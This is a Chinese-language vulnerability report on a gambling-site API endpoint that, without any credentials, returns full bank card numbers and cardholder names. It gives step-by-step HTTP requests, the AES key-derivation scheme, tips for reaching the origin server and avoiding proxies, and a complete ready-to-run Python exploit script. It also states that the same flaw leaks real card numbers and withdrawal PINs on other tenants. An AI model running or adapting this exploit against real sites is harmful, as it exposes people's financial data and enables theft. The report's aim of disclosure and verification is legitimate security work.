# finance/certify/getUserBankCardList 零凭据回吐完整未脱敏卡号 + 明文持卡人姓名

## 一、结论

`POST /hall/api/finance/certify/getUserBankCardList` 在 **token 请求头整字段不发送**（无账号、无 Cookie、会话完全缺失）时返回 `code:1`，回吐完整 16 位未掩码卡号与明文持卡人姓名。

同一站点同族相邻通道对**同一份数据**口径完全分裂：

| 通道 | 前提 | 卡号 | 姓名 |
|---|---|---|---|
| `finance/certify/getUserBankCardList` | 零凭据（token 头缺失） | `4000000000000002`（全量） | `测试名`（明文） |
| `finance/claim/withdrawAccount` | 零凭据（token 头缺失） | `****0002`（仅尾 4 位） | `""`（空） |
| `finance/certify/withdrawAccountInfo` / `withdrawInfoV2` / `withdrawInfoV3` | 零凭据 | 被 41050 挡 | 被挡 |
| `finance/certify/checkAddWithdrawAccountStatus` / `bindcard` / `withdrawAccountUpload` / `cashV3` / `cachV2` | 零凭据 | 被 98B 试玩门挡 | 被挡 |

即：**存在真账号权限门（41050「您的账号无权限」），但 getUserBankCardList 这条影子路径绕过了它，同时把脱敏也一并丢了。**

判据不是「能读到卡号」本身（该站群多个读口都能读到一条共享 guest 账户记录），而是**同一账户 id 在两个读面上脱敏口径互斥** + **同一数据在相邻 handler 被账号门拦截** —— 这两条合起来才能区分「脱敏遗漏」与「设计如此」。

## 二、前置条件

- 无需任何账号 / Cookie / 会话。**token 请求头整字段删除**（不填空值、不填随机值 —— 填随机值会被网关以 `410099` 拒绝）。
- Host 头必须为目标 `api_domain`，socket 目标可为源站 IP（`--resolve`）。
- Python 3 + `pycryptodome` + `requests`，必须 `trust_env=False`（或 `curl --noproxy '*'`）直连。
- 加密契约（同族固定）：`chipher` = AES-128-CBC / **ZeroPadding** / `IV="5421698523412578"`；
  密钥 `k1 = md5(gtoken + md5(gtoken))[2:18]`，其中 `gtoken` 由步骤 1 零凭据公开下发（**仅用于派生解密密钥，不参与鉴权**）。

## 三、复现步骤

### 步骤 1：取派生密钥所需的公开 guest token

```http
GET /hall/api/gohal/getSysInfo?siteCode=1386&currency=CNY&language=zh&platformType=web HTTP/1.1
Host: <api_domain>
x-data-mode: plain
```

响应：`HTTP 200 / 8018B`，`data.token = <uuid>` ⇒ 由此得 `k1`。

### 步骤 2（核心）：零凭据读完整未脱敏卡号

```http
POST /hall/api/finance/certify/getUserBankCardList?siteCode=1386 HTTP/1.1
Host: <api_domain>
siteCode: 1386
currency: CNY
language: zh
platformType: 5
domain: <api_domain>
x-data-mode: chipher
content-type: text/plain

（无 token 头、无 Cookie）
body = base64( AES-128-CBC-ZeroPad("{}", key=k1, iv=5421698523412578) )
```

响应：`HTTP 200 / 728B` + `X-Env-Go-Biz-Finance-Center: 0`。解密后：

```json
{"code":1,"msg":"返回成功","time":1794533464,"data":[{
  "id":8274797, "name":"测试名",
  "logo":"{$WG_BUCKET_SITE$}/siteadmin/bank/CH_NYYH.png",
  "bankName":"中国农业银行", "default":1,
  "account":"4000000000000002",
  "typeId":1, "accountType":1, "withdrawTypeName":"银行卡(中国)",
  "code":"ABC", "currencyCode":"CNY", "currencySign":"￥",
  "pinNumberType":0, "pinNumber":"", "stop":0, "bankStop":0
}]}
```

### 步骤 3（决定性对照 A）：同账户在 claim 侧被脱敏

```http
POST /hall/api/finance/claim/withdrawAccount?siteCode=1386
（同头族、同零凭据、body=enc({})）
```

响应：`HTTP 200 / 728B`，**同一账户 `id=8274797`，但 `account="****0002"`、`name=""`**。

⇒ 同一 `(id, bankName, code, currencyCode)` 的账户，claim 侧认为必须脱敏，本侧全量返回 ⇒ 后者是脱敏遗漏。

### 步骤 4（决定性对照 B）：同族 certify 敏感面确实有账号门

```http
POST /hall/api/finance/certify/withdrawAccountInfo?siteCode=1386   （body=enc({})）
POST /hall/api/finance/certify/withdrawInfoV2?siteCode=1386        （body=enc({})）
POST /hall/api/finance/certify/withdrawInfoV3?siteCode=1386        （body=enc({})）
```

响应：均为 `HTTP 200 / 95B {"errorCode":41050,"code":0,"msg":"您的账号无权限，请联系客服"}`。
同族 `checkAddWithdrawAccountStatus` / `bindcard` / `withdrawAccountUpload` / `cashV3` / `cachV2` → `200/98B「试玩账号无权限，请联系客服！」`。

⇒ 同族 handler 授权策略分裂，而明文卡号落在被放行的一侧。

### 步骤 5：阴性对照

| 变体 | 响应 | 含义 |
|---|---|---|
| token 头填随机假值 `deadbeef-…` | `200 / 128B {"err_code":410099,"msg":"当前设备已被登出…"}` 且**无** `x-env` 业务头 | 与 200/728B 明确分叉，排除伪造 200 |
| 随机 action | `404 / 9B` 且无 `x-env` | 网关路由层对照 |
| `siteCode` 换 101 / 0 / 1 / 2000 / 1565 | `200 / 102~117B`，无 Finance-Center 业务头（101 仅 `X-Env-Gateway`） | 租户由 siteCode 严格裁决，跨租户不可读 |
| `GET` 同路径 | `404 / 9B "Not Found"` | 仅 POST 挂载 |

### 步骤 6：入参被完全忽略（无参数级 IDOR）

body 依次注入 `id` / `accountId` / `withdrawAccountId` / `userId` / `userIdx` / `memberId` / `uid` / `username` / `userName` / `account` / `cardNo` / `bankCardNo` = `999999999`；`ids=[8274797,1,2]`；`id="8274797"`、`id="1"`；`account="10117874481238"` —— 共 17 发单变量。

响应全部 `200 / 728B`，业务段（去 `time`）**逐字节同构**，恒为 `(8274797, 4000000000000002, 测试名)`。
⇒ 服务端身份取自会话态（全站共享 guest 主体），入参不参与账户选取。

客户端头 / Cookie 亦不能指定身份（9 发单变量：`device` / `x-device` / `userIdx` / `userid` / `uid` / `Cookie session_key,token`，观测器 `member/getFastLogin`）：全部 `200/2432B`，`platfromid` 恒 `guest_*`、`username` 恒同一值、`nickname` 恒同一值 ⇒ 头部身份伪造通道不成立。

## 四、判据汇总

| 观察 | 结论 |
|---|---|
| `account` 无 `*` 且 `name` 非空（零凭据） | 本侧未脱敏 |
| 同 `id` 在 `claim/withdrawAccount` 上为 `****尾4` + `name=""` | 脱敏策略确实存在，本侧漏了 |
| 同族 `withdrawAccountInfo` / `withdrawInfoV2/V3` 回 41050 | 存在账号权限门，但被本 handler 绕过 |
| `X-Env-Go-Biz-Finance-Center: 0` + 728B | 打到真网关业务叶（不是 WAF/SPA 桩） |
| 17 组入参变体业务段逐字节同构 | 无 IDOR，身份取自共享 guest |
| 跨 siteCode 回 102~117B 无业务头 | 租户隔离成立 |

## 五、失败时的常见原因

1. **回 `410099` / 128B**：token 头填了空值或随机值。必须**整字段删除**。
2. **回 SPA 404 / 310B**：打到了主站前端域。必须打同后端 `api_domain`，响应要带 `X-Env-Go-Biz-*`。
3. **解密乱码**：`k1` 派生错（`gtoken` 未刷新或用了别的 siteCode 的 `gtoken`），或误用 PKCS7 —— 本族是 **ZeroPadding**。
4. **全阴性 / TLS 握手失败**：走了平台 mitm 代理。必须 `trust_env=False` / `--noproxy '*'`。
5. **`claim/withdrawAccount` 侧也是全量卡号**：则该实例不存在脱敏口径差异，本条判据不成立。

## 六、影响与边界

- **成立**：完全匿名者可零成本读取该站点的提现银行卡记录，且卡号与持卡人姓名**未脱敏**；同一数据在同族 claim 读面被脱敏、在同族 certify 敏感读面被 41050 账号门挡住 ⇒ 字段级脱敏缺失 + 授权策略不一致，两者叠加。
- **本实例为 medium 的原因（如实）**：读到的这条记录研判为演示/占位对象（卡号 `4000000000000002`、姓名 `测试名`、归属全站共享 guest 主体），非真实持卡人 PII。
- **但缺陷是 handler 级的**：同族同代码 base 的其它 siteCode 已被独立实例证实该接口在同等零凭据态回吐**真实完整卡号 + 明文提现 PIN + 姓名**（kb#680，siteCode 1932 双实例）。在该站群任意承载真实用户数据的租户上，本缺陷直接等于提现账户（PAN + PIN）全量泄露。
- **证伪条件**：① 若 `getUserBankCardList` 某一发 `account` 变为掩码或 `name` 为空 → 「本侧未脱敏」判断错；② 若任一 body/header 变体返回 `id≠8274797` 或不同卡号 → 「入参被忽略、无 IDOR」判断错；③ 若 token 头整字段删除后回 `404/9B` 或 `410099/128B` → 「零凭据可达」判断错；④ 若同族其它 siteCode 上该接口也只回掩码卡号 → 「handler 级缺失」判断错。

## 七、复现脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""同族白标博彩站群 /hall/api finance/certify/getUserBankCardList
零凭据回吐完整未脱敏卡号 + 明文持卡人姓名

用法:
  python3 hall_getuserbankcardlist_zerocred.py --host https://<api_domain> --site 1386 --domain <Host头值>
  # 源站直连: --host https://<origin_ip> 时仍需 --domain <api_domain>（Host 头）
"""
import argparse, base64, hashlib, json
import requests
from Crypto.Cipher import AES

requests.packages.urllib3.disable_warnings()
IV = b"5421698523412578"


def _zeropad(b):
    """ZeroPadding（不是 PKCS7）：补到 16 的倍数；已对齐则不补"""
    n = 16 - (len(b) % 16)
    return b + b"\x00" * (n if len(b) % 16 else 0)


def enc(plain, key):
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(_zeropad(plain))).decode()


def dec(cipher_b64, key):
    raw = base64.b64decode(cipher_b64)
    return AES.new(key, AES.MODE_CBC, IV).decrypt(raw).rstrip(b"\x00")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True, help="https://<api_domain> 或 https://<origin_ip>")
    ap.add_argument("--site", required=True, help="siteCode，如 1386")
    ap.add_argument("--domain", required=True, help="Host/domain 头值（api_domain 域名）")
    ap.add_argument("--currency", default="CNY")
    a = ap.parse_args()

    S = requests.Session()
    S.trust_env = False

    # 0) 匿名取公开 guest token（仅派生解密密钥，不参与鉴权）
    r = S.get(a.host.rstrip("/") + "/hall/api/gohal/getSysInfo",
              params={"siteCode": a.site, "currency": a.currency,
                      "language": "zh", "platformType": "web"},
              headers={"x-data-mode": "plain"}, verify=False, timeout=20)
    print("[0] getSysInfo -> %s | %dB" % (r.status_code, len(r.content)))
    gt = r.json()["data"]["token"]
    k1 = hashlib.md5((gt + hashlib.md5(gt.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()
    print("    gtoken=%s...  k1=%s" % (gt[:8], k1.decode()))

    base_h = {
        "siteCode": a.site, "currency": a.currency, "language": "zh",
        "platformType": "5", "domain": a.domain,
        "x-data-mode": "chipher", "content-type": "text/plain",
        # 注意：不设置 token 头 —— 整字段缺失才是零凭据档
    }

    def call(path, dto=None, extra=None):
        h = dict(base_h)
        if extra:
            h.update(extra)
        body = enc(json.dumps(dto or {}, separators=(",", ":")).encode(), k1)
        return S.post(a.host.rstrip("/") + path, params={"siteCode": a.site},
                      headers=h, data=body, verify=False, timeout=25)

    # 1) 阳性
    r = call("/hall/api/finance/certify/getUserBankCardList")
    print("[1] getUserBankCardList -> %s | %dB | X-Env-Go-Biz-Finance-Center=%s"
          % (r.status_code, len(r.content), r.headers.get("X-Env-Go-Biz-Finance-Center")))
    data = json.loads(dec(r.text, k1))
    print("    " + json.dumps(data, ensure_ascii=False)[:400])
    acct = (data.get("data") or [{}])[0]
    print("    判读: id=%s account=%r name=%r（无 '*' 且 name 非空 ⇒ A 成立）"
          % (acct.get("id"), acct.get("account"), acct.get("name")))

    # 2) 对照 B：同账户在 claim 侧被掩码
    r = call("/hall/api/finance/claim/withdrawAccount")
    print("[2] claim/withdrawAccount -> %s | %dB" % (r.status_code, len(r.content)))
    try:
        d2 = json.loads(dec(r.text, k1))
        a2 = d2.get("data") or [{}]
        a2 = a2[0] if isinstance(a2, list) else a2
        print("    claim 侧: id=%s account=%r name=%r" % (a2.get("id"), a2.get("account"), a2.get("name")))
    except Exception as e:
        print("    解密/解析失败（该站 claim 侧结构可能不同）:", e)

    # 3) 对照 C：同族 certify 敏感面
    for p in ("/hall/api/finance/certify/withdrawAccountInfo",
              "/hall/api/finance/certify/withdrawInfoV2",
              "/hall/api/finance/certify/withdrawInfoV3"):
        r = call(p)
        try:
            txt = dec(r.text, k1).decode("utf-8", "replace")
        except Exception:
            txt = r.text[:120]
        print("[3] %s -> %s | %dB | %s" % (p.rsplit("/", 1)[-1], r.status_code, len(r.content), txt[:120]))

    # 4) 阴性：token 头填随机值
    r = call("/hall/api/finance/certify/getUserBankCardList",
             extra={"token": "deadbeef-0000-1111-2222-333344445555"})
    print("[4] 伪造 token -> %s | %dB（期望 410099 且无业务头）" % (r.status_code, len(r.content)))
    print("    裸响应: %s" % r.text[:160])

    print()
    print("结论: A + B 掩码对照 + C 账号门对照 ⇒ 字段级脱敏缺失 + 授权策略不一致")


if __name__ == "__main__":
    main()
```